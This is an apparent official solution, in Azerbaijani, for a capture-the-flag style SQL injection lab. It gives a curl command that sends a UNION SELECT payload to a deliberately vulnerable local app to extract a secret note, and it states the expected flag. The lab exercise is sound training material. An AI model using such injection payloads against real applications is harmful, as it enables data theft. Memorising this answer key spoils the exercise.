# M21-L02: SQL injection — Rəsmi Həll İzahı

`cyberlab/m20-redteam:latest` konteyneri daxilində `http://127.0.0.1:8088` ünvanında işləyən real zəif tətbiqdə `/search?q=` endpointinə `UNION SELECT` payloadı göndərin:

```bash
curl -sgG "http://127.0.0.1:8088/search" --data-urlencode "q=' UNION SELECT id, secret_note FROM products WHERE name='INTERNAL_VAULT'--" | jq -r '.results[][1]' | grep -o 'FLAG{[^}]*}' > /lab/workspace/answer.txt
```

Gözlənilən nəticə (`/lab/workspace/answer.txt`): `FLAG{real_sqli_sqlite_lab}`
